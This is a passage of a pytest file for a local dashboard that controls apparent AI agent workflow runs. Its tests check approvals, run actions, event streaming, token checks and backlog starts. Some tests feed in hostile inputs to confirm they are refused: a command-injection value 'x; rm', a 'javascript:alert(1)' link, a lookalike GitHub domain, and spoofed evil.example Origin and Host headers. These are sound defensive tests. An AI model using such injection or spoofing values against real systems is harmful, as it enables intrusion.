    newest = spec_run.revisions("docs/plans/x.md")[-1]["sha"]
    viewed = [{"path": "docs/plans/x.md", "sha": newest}]
    assert dash.post(f"/api/runs/{spec_run.run.id}/approve", {"viewed": viewed})[0] == 200
    event = [e for e in spec_run.run.events.read() if e["type"] == "phase_approved"][-1]
    assert event["produced"] == viewed and event["viewed"] == viewed


@pytest.mark.parametrize("viewed", ["x", [{"path": "a"}], [{"path": "a", "sha": "zz"}],
                                    [{"path": "", "sha": "a" * 40}], [{"path": "a", "sha": "a" * 40, "x": 1}],
                                    [{"path": "a", "sha": "a" * 40}] * 101])
def test_a_malformed_viewed_is_a_400_and_approves_nothing(dash, viewed):
    run = awaiting(dash.flow, phase="define")
    assert dash.post(f"/api/runs/{run.id}/approve", {"viewed": viewed})[0] == 400
    assert not [e for e in run.events.read() if e["type"] == "phase_approved"]


def test_approving_a_phase_rests_the_card_where_it_is(dash):
    run = awaiting(dash.flow, phase="define")
    assert dash.post(f"/api/runs/{run.id}/approve")[0] == 200
    card = card_of(dash)
    assert (card["status"], card["column"], card["badge"]) == ("ready", "define", "ready")


def test_approving_a_stop_inside_a_phase_still_resumes_at_once(dash):
    run = dash.flow.new_run()
    run.emit("hitl_raised", kind="blocked", key="build/impl", summary="stuck")
    status, _, body = dash.post(f"/api/runs/{run.id}/approve")
    assert status == 200 and payload(body)["resumed"] is True
    assert len(dash.spawned) == 1


def test_continuing_a_ready_card_starts_one_detached_runner(dash):
    run = ready(dash.flow)
    status, _, body = dash.post(f"/api/runs/{run.id}/resume")
    assert status == 200 and payload(body)["resumed"] is True
    run.refresh()
    assert run.state["status"] == "running"
    (spawn,) = dash.spawned
    assert spawn["command"][-2:] == ["resume", run.id]
    assert spawn["command"][1].endswith("flow.py")
    assert spawn["start_new_session"] is True and spawn["stdin"] == subprocess.DEVNULL
    assert spawn["stdout"].name == str(run.dir / "runner.log") and spawn["cwd"] == run.repo


def test_marking_a_ready_card_done_records_it_and_starts_the_runner(dash):
    run = with_work(dash.flow, ready(dash.flow, phase="define"))
    status, _, body = dash.post(f"/api/runs/{run.id}/done")
    assert status == 200 and payload(body)["resumed"] is True
    run.refresh()
    assert run.state["marked_done"]["phase"] == "define" and run.state["marked_done"]["by"] == "dashboard"
    assert [s["command"][-2:] for s in dash.spawned] == [["resume", run.id]]


def test_marking_a_card_done_is_refused_unless_it_is_ready(dash):
    run = awaiting(dash.flow)
    status, _, body = dash.post(f"/api/runs/{run.id}/done")
    assert status == 409 and "not ready" in payload(body)["error"]
    assert dash.spawned == []


def test_marking_a_card_done_needs_the_token_and_our_origin(dash):
    run = with_work(dash.flow, ready(dash.flow))
    assert dash.post(f"/api/runs/{run.id}/done", token=None)[0] == 403
    assert dash.post(f"/api/runs/{run.id}/done", headers={"Origin": "https://evil.example"})[0] == 403
    run.refresh()
    assert run.state["status"] == "ready" and dash.spawned == []


@pytest.mark.parametrize("lane, phase, following", [
    ("feature", "define", ["plan", "build", "verify", "review"]),
    ("bug", "define", ["build", "verify", "review"]),
    ("feature", "review", []),
    ("design", "define", []),
])
def test_a_ready_card_names_the_phases_still_ahead(dash, lane, phase, following):
    ready(dash.flow, "x", phase, lane)
    assert card_of(dash)["ready"] == {"phase": phase, "next": following[0] if following else None, "skips": following}


def test_only_a_ready_card_offers_a_move(dash):
    awaiting(dash.flow)
    assert card_of(dash)["ready"] is None


def test_a_run_marked_done_lands_in_done_even_when_started_with_to(dash):
    run = dash.flow.new_run()
    run.emit("run_options", to_phase="define")
    run.emit("phase_started", phase="define")
    run.emit("phase_ready", phase="define")
    run.emit("run_marked_done", phase="define", by="me")
    run.emit("run_finished")
    card = card_of(dash)
    assert (card["column"], card["badge"]) == ("Done", "done")


@pytest.mark.parametrize("url, link", [
    ("https://github.com/acme/repo/pull/42", "https://github.com/acme/repo/pull/42"),
    ("javascript:alert(1)", None),
    ("https://github.com.evil.example/acme/repo/pull/42", None),
    ("http://github.com/acme/repo/pull/42", None),
])
def test_a_card_links_only_to_a_github_pull_request(dash, url, link):
    run = dash.flow.new_run()
    run.emit("pr_opened", url=url, key="ship/finish")
    assert card_of(dash)["pr_link"] == link


def test_dashboard_approve_defaults_to_what_the_run_waits_on(dash):
    run = awaiting(dash.flow)
    assert dash.post(f"/api/runs/{run.id}/approve")[0] == 200
    run.refresh()
    assert run.state["phases"]["plan"]["status"] == "approved"


def test_dashboard_reject_starts_refine(dash):
    run = awaiting(dash.flow)
    note = "Thêm bước kiểm tra mã khách hàng"
    status, _, body = dash.post(f"/api/runs/{run.id}/reject", {"note": note})
    assert status == 200
    run.refresh()
    assert run.state["refine"] == {"phase": "plan", "round": 1, "note": note}
    assert run.refine_note_path("plan", 1).read_text(encoding="utf-8").count(note) == 1
    assert [e["by"] for e in dash.flow.events(run, "phase_rejected")] == ["dashboard"]
    (spawn,) = dash.spawned
    assert spawn["command"][-2:] == ["resume", run.id]
    status, _, body = dash.post(f"/api/runs/{run.id}/reject", {"note": "   "})
    assert status in (400, 409)


def test_dashboard_answer(dash):
    run = dash.flow.new_run()
    questions = [hitl.Question("q1", "Bộ nhớ đệm bao lâu?", [hitl.Option("A", "1 giờ", True)], [], "spec_gap"),
                 hitl.Question("q2", "Ai duyệt?", [], [], "other")]
    hitl.raise_hitl(dash.flow.cfg, run, "needs_human", "define/draft", "Cần quyết định", questions)
    status, _, body = dash.post(f"/api/runs/{run.id}/answer", {"answers": {"q1": "A"}})
    assert status == 200 and payload(body) == {"ok": True, "complete": False, "pending": ["q2"], "resumed": False}
    assert dash.spawned == []
    status, _, body = dash.post(f"/api/runs/{run.id}/answer", {"key": "define/draft", "answers": {"q2": "Chị Hà"}})
    assert status == 200 and payload(body)["complete"] is True
    run.refresh()
    (answered,) = dash.flow.events(run, "hitl_answered")
    assert answered["answers"] == {"q1": "A", "q2": "Chị Hà"} and answered["by"] == "dashboard"
    assert run.state["waiting"] is None and len(dash.spawned) == 1
    assert dash.post(f"/api/runs/{run.id}/answer", {"answers": {"q1": 3}})[0] == 400


def test_dashboard_pause_resume_cancel_retry(dash):
    run = dash.flow.new_run()
    assert dash.post(f"/api/runs/{run.id}/pause")[0] == 200
    assert dash.spawned == []  # pausing starts nothing
    status, _, body = dash.post(f"/api/runs/{run.id}/pause")
    assert status == 409 and "already paused" in payload(body)["error"]
    assert dash.post(f"/api/runs/{run.id}/resume")[0] == 200
    run.refresh()
    assert [e["by"] for e in dash.flow.events(run, "run_resumed")] == ["dashboard"]
    assert [s["command"][-2:] for s in dash.spawned] == [["resume", run.id]]

    status, _, body = dash.post(f"/api/runs/{run.id}/retry")
    assert status == 409 and "no failed step" in payload(body)["error"]
    run.emit("step_started", key="build/x", phase="build")
    lock = run.lock()
    assert lock.acquire()
    try:
        status, _, body = dash.post(f"/api/runs/{run.id}/retry", {"key": "build/x"})
        assert status == 409 and "runner is working" in payload(body)["error"]
    finally:
        lock.release()

    assert dash.post(f"/api/runs/{run.id}/cancel")[0] == 200
    run.refresh()
    assert run.state["status"] == "cancelled" and len(dash.spawned) == 1
    assert dash.post(f"/api/runs/{run.id}/cancel")[0] == 409


def test_action_on_a_live_runner_does_not_spawn_a_second(dash):
    run = ready(dash.flow)
    lock = run.lock()
    assert lock.acquire()
    try:
        status, _, body = dash.post(f"/api/runs/{run.id}/resume")
        assert status == 200 and payload(body)["resumed"] is False
    finally:
        lock.release()
    assert dash.spawned == []


# --------------------------------------------------------------------------- the actions a run's state allows


def _paused(flow):
    run = flow.new_run()
    pause(run, "me")
    return run


def _questions(flow):
    run = flow.new_run()
    questions = [hitl.Question("q1", "How long?", [hitl.Option("A", "1h", True)], [], "spec_gap")]
    hitl.raise_hitl(flow.cfg, run, "needs_human", "define/draft", "Needs a decision", questions)
    return run


def _stalled(flow):
    run = flow.new_run()
    run.emit("phase_started", phase="build")
    run.emit("step_started", key="build/x", phase="build")
    return run


def _failed_step(flow):
    run = _stalled(flow)
    run.emit("step_finished", key="build/x", status="failed")
    return run


def _cancelled(flow):
    run = flow.new_run()
    cancel(run, "t", cfg=flow.cfg)
    return run


def _stop(kind: str):
    def build(flow):
        run = flow.new_run()
        run.emit("phase_started", phase="build")
        hitl.raise_hitl(flow.cfg, run, kind, "build/x", f"stopped: {kind}")
        return run
    return build


BUILDERS = {
    "paused": _paused,
    "ready": lambda flow: ready(flow),
    "ready_with_work": lambda flow: with_work(flow, ready(flow)),
    "phase_approval": lambda flow: awaiting(flow),
    "questions": _questions,
    "environment": _stop(hitl.ENVIRONMENT),
    "preflight_failed": _stop("preflight_failed"),
    "blocked_repeat": _stop("blocked_repeat"),
    "stalled": _stalled,
    "failed_step": _failed_step,
    "failed_step_live": _failed_step,  # the same run, with a runner holding its lock (taken in the test)
    "done": lambda flow: finished_run(flow),
    "cancelled": _cancelled,
}
LIVE = ("failed_step_live",)
NOTES = ("blocked_repeat",)  # a stop that only a note approves
PAUSE_CANCEL = ["pause", "cancel"]


def body_for(build: str, action: str) -> dict:
    """What the action needs to succeed on this state: a phase approval takes no note, a repeated block needs one."""
    if action == "approve":
        return {"note": "go"} if build in NOTES else {}
    return {"reject": {"note": "redo"}, "answer": {"answers": {"q1": "A"}}}.get(action, {})


@pytest.mark.parametrize("build, listed", [
    ("paused",           ["resume", "cancel"]),
    ("ready",            ["resume", "cancel"]),               # no work in the checkout -> no done
    ("ready_with_work",  ["resume", "done", "cancel"]),
    ("phase_approval",   ["approve", "reject", "pause", "cancel"]),
    ("questions",        ["answer", "reject", "pause", "cancel"]),
    ("environment",      ["approve", "pause", "cancel"]),     # hitl.reject refuses an environment stop
    ("preflight_failed", ["approve", "pause", "cancel"]),     # and a preflight one
    ("blocked_repeat",   ["approve", "reject", "pause", "cancel"]),  # approve needs a note: body_for gives it one
    ("stalled",          ["resume", "pause", "cancel"]),
    ("failed_step",      ["resume", "pause", "retry", "cancel"]),
    ("failed_step_live", PAUSE_CANCEL),                       # a live runner: nothing to retry or resume
    ("done",             []),
    ("cancelled",        []),
])
@pytest.mark.parametrize("action", RUN_ACTIONS)
def test_listed_actions_succeed_and_unlisted_ones_are_refused(dash, build, listed, action):
    run = BUILDERS[build](dash.flow)
    lock = run.lock() if build in LIVE else None
    if lock is not None:
        assert lock.acquire()
    try:
        assert available_actions(run) == listed
        status, _, body = dash.post(f"/api/runs/{run.id}/{action}", body_for(build, action))
    finally:
        if lock is not None:
            lock.release()
    if action in listed:
        assert status == 200, (status, payload(body))
    elif action == "resume" and build not in ("done", "cancelled"):
        # the one wrong press the routes allow: resume answers 200 and starts a runner (or sees one live). Hiding
        # the button is what prevents it
        assert status == 200, (status, payload(body))
    else:
        assert status == 409, (status, payload(body))


def test_a_repeated_block_lists_approve_though_only_an_approval_with_a_note_goes_through(dash):
    """The known over-listing: `available_actions` cannot know whether the person will write a note."""
    run = BUILDERS["blocked_repeat"](dash.flow)
    assert "approve" in available_actions(run)
    status, _, body = dash.post(f"/api/runs/{run.id}/approve", {})
    assert status == 409 and "with nothing changed" in payload(body)["error"]
    assert dash.post(f"/api/runs/{run.id}/approve", {"note": "fixed the cause"})[0] == 200


def test_a_retro_run_lists_only_pause_and_cancel(dash):
    run = Run.create(dash.flow.cfg, dash.flow.root, RETRO_PIPELINE, {}, engine_pipeline=True)
    run.emit("phase_started", phase="retro")
    assert available_actions(run) == PAUSE_CANCEL
    for action in ("approve", "reject", "answer", "resume", "done", "retry"):
        status, _, body = dash.post(f"/api/runs/{run.id}/{action}", body_for("retro", action))
        assert status == 409, (action, status, payload(body))
    assert dash.spawned == []


def test_a_retro_run_that_waits_still_lists_only_pause_and_cancel(dash):
    run = Run.create(dash.flow.cfg, dash.flow.root, RETRO_PIPELINE, {}, engine_pipeline=True)
    run.emit("phase_started", phase="retro")
    questions = [hitl.Question("q1", "Which?", [hitl.Option("A", "this", True)], [], "other")]
    hitl.raise_hitl(dash.flow.cfg, run, "needs_human", "retro/draft", "Stopped", questions)
    assert available_actions(run) == PAUSE_CANCEL
    for action in ("approve", "reject", "answer", "resume", "retry"):
        status, _, body = dash.post(f"/api/runs/{run.id}/{action}", body_for("retro", action))
        assert status == 409, (action, status, payload(body))


# --------------------------------------------------------------------------- live updates


def test_sse_streams_new_events(dash):
    run = awaiting(dash.flow)
    conn = http.client.HTTPConnection("127.0.0.1", dash.port, timeout=5)
    try:
        conn.request("GET", f"/api/events?token={TOKEN}")
        response = conn.getresponse()
        assert response.status == 200 and response.getheader("Content-Type").startswith("text/event-stream")
        assert response.fp.readline() == b": connected\n"  # the stream's starting point is fixed once this arrives
        run.emit("run_paused", by="sse-test")
        deadline = time.monotonic() + 2.0
        seen = None
        while time.monotonic() < deadline and seen is None:
            line = response.fp.readline().decode("utf-8")
            if line.startswith("data: "):
                message = json.loads(line[len("data: "):])
                if message["event"]["type"] == "run_paused":
                    seen = message
        assert seen is not None and time.monotonic() <= deadline
        assert seen["run_id"] == run.id and seen["event"]["by"] == "sse-test"
    finally:
        conn.close()


def test_a_quiet_stream_coalesces_agent_turns(dash):
    run = awaiting(dash.flow)
    run.emit("agent_started", agent="claude", pid=os.getpid(), model="opus", effort="high", step="plan/plan", role="plan")
    run.emit("agent_session", session_id="s-1", model="claude-opus-5-5", key="plan/plan", pid=os.getpid())
    conn = http.client.HTTPConnection("127.0.0.1", dash.port, timeout=5)
    try:
        conn.request("GET", f"/api/events?quiet=1&token={TOKEN}")
        response = conn.getresponse()
        assert response.fp.readline() == b": connected\n"
        for i in range(10):
            run.emit("agent_turn", session_id="s-1", key="plan/plan", tokens=100 + i, context_pct=10 + i,
                     cost=0.01 * i, last_tool=f"Edit-{i}")
        run.emit("run_paused", by="t")
        seen = []

        def read() -> None:  # the stream goes quiet after the last message, so a blocked read must not stall the test
            try:
                while line := response.fp.readline().decode("utf-8"):
                    if line.startswith("data: "):
                        seen.append(json.loads(line[6:])["event"])
            except (OSError, ValueError):
                pass

        reader = threading.Thread(target=read, daemon=True)
        reader.start()
        time.sleep(3.5)
        snapshot = list(seen)
    finally:
        conn.close()
    seen = snapshot
    types = [e["type"] for e in seen]
    assert "agent_turn" not in types and "run_paused" in types
    activity = [e for e in seen if e["type"] == "agent_activity"]
    assert 1 <= len(activity) <= 2 and activity[-1]["last_tool"] == "Edit-9"


def test_sse_reports_runs_created_after_connecting(dash):
    conn = http.client.HTTPConnection("127.0.0.1", dash.port, timeout=5)
    try:
        conn.request("GET", "/api/events", headers={"X-Agentflow-Token": TOKEN})
        response = conn.getresponse()
        assert response.fp.readline() == b": connected\n"
        run = dash.flow.new_run({"module": "later"})
        deadline = time.monotonic() + 2.0
        types: list[str] = []
        while time.monotonic() < deadline and "run_started" not in types:
            line = response.fp.readline().decode("utf-8")
            if line.startswith("data: "):
                message = json.loads(line[len("data: "):])
                if message["run_id"] == run.id:
                    types.append(message["event"]["type"])
        assert "run_started" in types
    finally:
        conn.close()


def test_cancelled_run_cannot_be_approved_from_the_dashboard(dash):
    from agentflow.run_control import cancel

    run = awaiting(dash.flow)
    cancel(run, by="me", cfg=dash.flow.cfg)
    before = run.events.last_seq()
    for action, body in (("approve", {"target": "plan"}), ("approve", {}), ("reject", {"note": "muộn rồi"})):
        status, _, raw = dash.post(f"/api/runs/{run.id}/{action}", body)
        assert status == 409 and "cancelled" in payload(raw)["error"], action
    assert run.events.last_seq() == before and dash.spawned == []


# --------------------------------------------------------------------------- the page and reloads


def test_tokenless_page_is_a_shell_without_run_data(dash):
    run = awaiting(dash.flow, "bi-mat")
    hitl.reject(run, "plan", "me", "ghi chú riêng tư")
    status, headers, body = dash.get("/", token=None)
    page = body.decode("utf-8")
    assert status == 200 and headers["content-type"].startswith("text/html")
    assert run.id not in page and "bi-mat" not in page and "ghi chú" not in page
    assert "agentflow dashboard" in page_source()  # it tells a visitor without a token where the URL comes from
    assert "default-src 'none'" in headers["content-security-policy"]
    assert headers["referrer-policy"] == "no-referrer" and headers["cache-control"] == "no-store"
    assert dash.get("/api/board", token=None)[0] == 403  # the data stays behind the token
    assert dash.get(f"/api/runs/{run.id}", token=None)[0] == 403
    assert dash.get("/index.html", token=None)[0] == 403  # only "/" itself is open
    assert dash.get("/", token=None, headers={"Host": "evil.example"})[0] == 403  # Host still checked


def test_dashboard_url_carries_the_token_in_the_fragment():
    from agentflow.dashboard import dashboard_url

    url = dashboard_url(7788, TOKEN)
    assert url == f"http://127.0.0.1:7788/#token={TOKEN}"
    assert "?" not in url  # never in a query string: fragments are not sent to the server or its log


def test_page_script_bootstraps_the_token_from_the_fragment_and_keeps_it_for_reloads():
    source = page_source()
    boot = source[source.index("const TOKEN"):source.index("const ui")]
    assert "location.hash" in boot  # the first visit reads #token=...
    assert 'sessionStorage.getItem("agentflow-token")' in boot  # a reload falls back to the stored token
    assert 'sessionStorage.setItem("agentflow-token"' in boot
    assert "history.replaceState" in boot and "location.search" not in boot  # the fragment is removed; no query token
    assert "open the URL printed by `agentflow dashboard`" in source  # what a tokenless visit shows


def test_run_drawer_never_hands_null_to_replace_children():
    """The DOM prints a null argument as the text "null"; only `el()` skips null children."""
    source = page_source()
    block = source[source.index("peek.replaceChildren(\n"):source.index("function closePeek")]
    assert not re.search(r":\s*null\b", block)


def test_a_route_hash_survives_the_token_boot():
    source = page_source()
    boot = source[source.index("const TOKEN"):source.index("const ui")]
    assert "if (match)" in boot and "if (location.hash)" not in boot   # only #token= is stripped


def test_hidden_wins_over_an_author_display_rule():
    """`.run-banner { display: flex }` (and `.set-grid`'s grid) would beat the user agent's `[hidden]` rule."""
    page = (AGENTFLOW / "dashboard.html").read_text(encoding="utf-8")
    assert "[hidden] { display: none !important; }" in page


def test_runs_have_hash_routes():
    source = page_source()
    for needle in ('"#/run/"', "hashchange", "function parseRoute", "function routeHash",
                   'RUN_TABS = ["overview", "spec", "plan", "agents", "activity", "gates", "files", "trace"]'):
        assert needle in source, needle


def test_run_page_and_peek_buttons_come_only_from_the_actions_list():
    run_js = (UI_DIR / "run.js").read_text(encoding="utf-8")
    drawer_js = (UI_DIR / "drawer.js").read_text(encoding="utf-8")
    block = run_js[run_js.index("const ACTION_BUTTONS"):run_js.index("\n};", run_js.index("const ACTION_BUTTONS"))]
    outside = run_js.replace(block, "") + drawer_js
    assert not re.search(r'act\([^)]*"(pause|resume|retry|cancel|done)"', outside)
    assert "detail.actions" in run_js and "detail.actions" in drawer_js


def test_an_unknown_run_says_so_and_links_back():
    assert "No run " in (UI_DIR / "run.js").read_text(encoding="utf-8")


def test_the_drawer_is_a_peek_with_an_open_run_button():
    drawer_js = (UI_DIR / "drawer.js").read_text(encoding="utf-8")
    assert "Open run" in drawer_js and "function openPeek" in drawer_js and "openDrawer" not in page_source()


def test_the_page_listens_quietly_and_refreshes_in_buckets():
    source = page_source()
    assert "/api/events?all=1&quiet=1&token=" in source
    on_message = source[source.index("stream.onmessage"):source.index("\n", source.index("stream.onmessage"))]
    assert "onStreamMessage" in on_message and "scheduleRefresh" not in source
    assert "agent_activity" in source and "patchActivity(" in source and "board_refresh_s" in source


def test_live_regions_patch_by_key():
    for name in ("board.js", "run.js", "drawer.js"):
        assert "patchChildren(" in (UI_DIR / name).read_text(encoding="utf-8"), name
    core = (UI_DIR / "core.js").read_text(encoding="utf-8")
    assert "function patchChildren" in core and "function throttle" in core and "data-sig" in core


def test_a_replaced_section_keeps_its_scroll():
    """A live run's log in a `pre` (max-height, overflow: auto) must not jump to the top when its section is rebuilt."""
    core = (UI_DIR / "core.js").read_text(encoding="utf-8")
    region = core[core.index("function patchChildren"):core.index("const entry =")]
    assert "scrollTop" in region and "scrollLeft" in region and '"pre, .scroll"' in region
    # the offsets are applied after the placement loop: a detached element ignores scrollTop
    call = "for (const [node, offsets] of scrolls) keepScroll(node, offsets);"
    assert call in region, "the offsets are never applied"
    assert region.index(call) > region.index("parent.insertBefore(node, cursor)")


def test_a_reconnect_marks_everything_dirty():
    main = (UI_DIR / "main.js").read_text(encoding="utf-8")
    onopen = main[main.index("stream.onopen"):main.index("stream.onmessage")]
    assert "dirty.board = true" in onopen and "dirty.agents = true" in onopen and "dirty.runs.add" in onopen


def test_sse_keeps_an_event_written_as_soon_as_the_headers_arrive(dash, monkeypatch):
    """A client acting on the 200 at once (the race): its event must still be streamed."""
    from agentflow import dashboard

    run = awaiting(dash.flow)
    real_end_headers = dashboard._Handler.end_headers

    def end_headers_then_act(handler):
        real_end_headers(handler)
        if handler.path.startswith("/api/events"):
            run.emit("run_paused", by="racer")

    monkeypatch.setattr(dashboard._Handler, "end_headers", end_headers_then_act)
    conn = http.client.HTTPConnection("127.0.0.1", dash.port, timeout=5)
    try:
        conn.request("GET", "/api/events", headers={"X-Agentflow-Token": TOKEN})
        response = conn.getresponse()
        deadline = time.monotonic() + 2.0
        seen = None
        while time.monotonic() < deadline and seen is None:
            line = response.fp.readline().decode("utf-8")
            if line.startswith("data: "):
                message = json.loads(line[len("data: "):])
                if message["event"]["type"] == "run_paused":
                    seen = message
        assert seen is not None and seen["event"]["by"] == "racer"
    finally:
        conn.close()


# --------------------------------------------------------------------------- the workflow


def test_workflow_route_needs_the_token_and_shows_every_phase(dash):
    assert dash.get("/api/workflow", token=None)[0] == 403
    status, _, body = dash.get("/api/workflow")
    view = payload(body)
    assert status == 200 and view["lanes"] == ["feature", "bug", "eval", "design"]
    assert [p["name"] for p in view["phases"]] == ["define", "plan", "build", "verify", "review", "ship"]
    assert all(step["lanes"] for phase in view["phases"] for step in phase["steps"])


def test_board_holds_every_lane_and_a_lane_narrows_it(dash):
    feature = awaiting(dash.flow)
    bug = Run.create(dash.flow.cfg, dash.flow.root, "bug", {"task": "lỗi"})
    data = payload(dash.get("/api/board")[2])
    assert data["columns"] == ["Backlog", "define", "plan", "build", "verify", "review", "ship", "Done"]
    assert {c["run_id"]: c["lane"] for c in data["cards"]} == {feature.id: "feature", bug.id: "bug"}
    narrowed = payload(dash.get("/api/board?lane=bug")[2])
    assert [c["run_id"] for c in narrowed["cards"]] == [bug.id] and narrowed["lane"] == "bug"


def test_run_detail_shows_the_runs_walk_of_the_workflow(dash):
    run = awaiting(dash.flow)
    detail = payload(dash.get(f"/api/runs/{run.id}")[2])
    phases = {p["name"]: p for p in detail["workflow"]}
    assert list(phases) == ["define", "plan", "build", "verify", "review", "ship"]
    assert phases["plan"]["status"] == "awaiting_approval"
    assert [(s["id"], s["skill"]) for s in phases["plan"]["steps"]] == [("plan", "writing-plans")]
    assert phases["verify"]["status"] == "not reached"


# --------------------------------------------------------------------------- a phase that needs no human


def test_approving_plan_starts_build_and_approving_define_rests(dash, flow_repo):
    dash.server.cfg = flow_repo.configure(autopilot=True)
    plan = awaiting(flow_repo, "crm", "plan")
    status, _, body = dash.post(f"/api/runs/{plan.id}/approve", {"target": "plan"})
    assert status == 200 and json.loads(body)["resumed"] is True
    assert plan.refresh()["status"] != "ready"
    define = awaiting(flow_repo, "ops", "define")
    status, _, body = dash.post(f"/api/runs/{define.id}/approve", {"target": "define"})
    assert status == 200 and define.refresh()["status"] == "ready"  # `plan` still has its human


def test_an_approval_does_not_rest_a_speculating_run(dash, flow_repo):
    dash.server.cfg = flow_repo.configure(autopilot=True)
    run = awaiting(flow_repo, "ops", "define")
    run.emit("speculation_started", phase="plan", after="define", basis={}, sha=None)  # the runner is drafting `plan`
    status, _, body = dash.post(f"/api/runs/{run.id}/approve", {"target": "define"})
    assert status == 200 and run.refresh()["status"] != "ready"  # that work is already running: nothing rests


def test_a_lane_with_no_plan_steps_goes_straight_on_after_define(dash, flow_repo):
    dash.server.cfg = flow_repo.configure(autopilot=True)
    run = Run.create(flow_repo.cfg, flow_repo.root, "bug", {"task": "lỗi"})
    run.emit("phase_started", phase="define")
    run.emit("phase_approval_raised", phase="define", round=0, summary="Phase define is done")
    assert dash.post(f"/api/runs/{run.id}/approve", {"target": "define"})[0] == 200
    assert run.refresh()["status"] != "ready"  # the next phase with work for a bug is `build`


def test_a_card_says_when_the_agent_is_on_it_and_when_ci_is(flow_repo):
    run = flow_repo.new_run({"module": "crm"})
    assert _badge({**run.state, "resolving": {"kind": "blocked"}}, "running", "build") == "agent fixing: blocked"
    assert _badge({**run.state, "ci": {"url": "x"}}, "running", "ship") == "waiting for CI"


# --------------------------------------------------------------------------- the Backlog (starting work from the page)

BACKLOG_MAP = """# Capability map

| Module id | Responsibility | Depends on | Spec |
|---|---|---|---|
| `a` | base | — | SPEC-a |
| `b` | bee | a | SPEC-b |
| `c` | sea | — | SPEC-c |
"""


class FakeSpawn:
    """Stands in for `spawn_run`: records each call and creates the run a real start would."""

    def __init__(self, flow) -> None:
        self.flow = flow
        self.calls: list[dict] = []
        self.error: str | None = None

    def __call__(self, repo, lane, params, **kw):
        from agentflow.module_queue import StartFailed

        self.calls.append({"lane": lane, "params": dict(params), **kw})
        if self.error:
            raise StartFailed(self.error)
        run = Run.create(self.flow.cfg, repo, lane, params)
        run.emit("run_updated", branch=f"flow/{lane}/{params.get('module') or params.get('issue')}")
        return run.id


@pytest.fixture
def bdash(flow_repo):
    (flow_repo.root / "docs/specs").mkdir(parents=True, exist_ok=True)
    (flow_repo.root / "docs/specs/CAPABILITY-MAP.md").write_text(BACKLOG_MAP, encoding="utf-8")
    run_git(flow_repo.root, "add", "-A")
    run_git(flow_repo.root, "commit", "-q", "-m", "map")
    spawn = FakeSpawn(flow_repo)
    server = make_server(flow_repo.root, flow_repo.cfg, "127.0.0.1", 0, TOKEN, spawn_run=spawn)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    dash = Dash(server, server.server_address[1], flow_repo, [])
    dash.fake = spawn
    yield dash
    server.close()
    thread.join(timeout=5)


def settle(dash) -> None:
    """Wait for every start the server began (they run on worker threads)."""
    for thread in list(dash.server.starts):
        thread.join(timeout=10)


def backlog_of(dash, lane: str | None = None) -> dict:
    path = "/api/board" + (f"?lane={lane}" if lane else "")
    return {c["key"]: c for c in payload(dash.get(path)[2])["backlog"]}


def test_the_board_carries_the_backlog_and_the_new_task_form(bdash):
    data = payload(bdash.get("/api/board")[2])
    cards = {c["key"]: c for c in data["backlog"]}
    assert sorted(cards) == ["module:a", "module:b", "module:c"]
    assert cards["module:a"]["status"] == "parallel" and cards["module:b"]["status"] == "blocked"
    assert cards["module:a"]["first_phase"] == "define"
    assert data["new_task"]["bug"] == ["issue", "task", "after"]
    assert data["lane_phases"]["bug"][0] == "define" and "sync_note" in data and "after_choices" in data
    assert data["modules"] == ["a", "b", "c"]  # what a new module may depend on
    assert "lane_labels" in data  # the form's plain words for each kind of work


def test_each_lane_sees_its_own_backlog_cards(bdash):
    code, _, body = bdash.post("/api/backlog", {"lane": "bug", "fields": {"issue": "7"}})
    assert code == 200 and payload(body)["key"].startswith("card:")
    assert sorted(k for k in backlog_of(bdash, "bug")) == [payload(body)["key"]]
    assert sorted(backlog_of(bdash, "feature")) == ["module:a", "module:b", "module:c"]
    assert len(backlog_of(bdash)) == 4


def test_a_bad_card_is_a_400_and_a_duplicate_a_409(bdash):
    assert bdash.post("/api/backlog", {"lane": "bug", "fields": {"issue": "x; rm"}})[0] == 400
    assert bdash.post("/api/backlog", {"lane": "nope", "fields": {"task": "t"}})[0] == 400
    assert bdash.post("/api/backlog", {"lane": "bug", "fields": "t"})[0] == 400
    assert bdash.post("/api/backlog", {"lane": "bug", "fields": {"issue": "7"}})[0] == 200
    code, _, body = bdash.post("/api/backlog", {"lane": "bug", "fields": {"issue": "7"}})
    assert code == 409 and "7" in payload(body)["error"]


def test_a_refused_request_logs_its_reason_with_its_status(bdash, capsys):
    assert bdash.post("/api/backlog", {"lane": "bug", "fields": {"issue": "x; rm"}})[0] == 400
    err = capsys.readouterr().err
    assert "dashboard: POST /api/backlog -> 400: --issue takes an issue number such as 42" in err
    assert TOKEN not in err


def test_a_reason_is_logged_once_and_never_against_the_next_request_on_the_connection(bdash, capsys):
    conn = http.client.HTTPConnection("127.0.0.1", bdash.port, timeout=5)  # one connection, two requests
    bad = json.dumps({"lane": "bug", "fields": {"issue": "x; rm"}})
    try:
        statuses = []
        for headers in ({"X-Agentflow-Token": TOKEN}, {}):  # the second has no token: a 403 with no reason
            conn.request("POST", "/api/backlog", body=bad, headers={"Content-Type": "application/json", **headers})
            response = conn.getresponse()
            response.read()
            statuses.append(response.status)
        assert statuses == [400, 403]
    finally:
        conn.close()
    lines = [line for line in capsys.readouterr().err.splitlines() if "/api/backlog ->" in line]
    assert lines[0].startswith("dashboard: POST /api/backlog -> 400: --issue takes")
    assert lines[1] == "dashboard: POST /api/backlog -> 403"


def test_starting_a_ready_module_answers_202_and_the_run_appears(bdash):
    code, _, body = bdash.post("/api/backlog/start", {"module": "c"})
    assert code == 202 and payload(body)["starting"] is True
    settle(bdash)
    assert bdash.fake.calls[0]["lane"] == "feature" and bdash.fake.calls[0]["params"] == {"module": "c"}
    assert "module:c" not in backlog_of(bdash)  # it is a run now
    assert [c["module"] for c in payload(bdash.get("/api/board")[2])["cards"]] == ["c"]


def test_starting_a_card_by_item_key(bdash):
    key = payload(bdash.post("/api/backlog", {"lane": "bug", "fields": {"task": "Traceback: x"}})[2])["key"]
    assert bdash.post("/api/backlog/start", {"item": key})[0] == 202
    settle(bdash)
    assert bdash.fake.calls[0]["params"] == {"task": "Traceback: x"}


def test_a_blocked_module_cannot_be_started_even_by_a_direct_post(bdash):
    code, _, body = bdash.post("/api/backlog/start", {"module": "b"})
    assert code == 409 and "a" in payload(body)["error"]
    settle(bdash)
    assert bdash.fake.calls == []


def test_a_start_that_fails_keeps_the_card_with_its_reason(bdash):
    bdash.fake.error = "error: gh is down"
    assert bdash.post("/api/backlog/start", {"module": "c"})[0] == 202
    settle(bdash)
    card = backlog_of(bdash)["module:c"]
    assert card["failure"] == "error: gh is down"
    bdash.fake.error = None
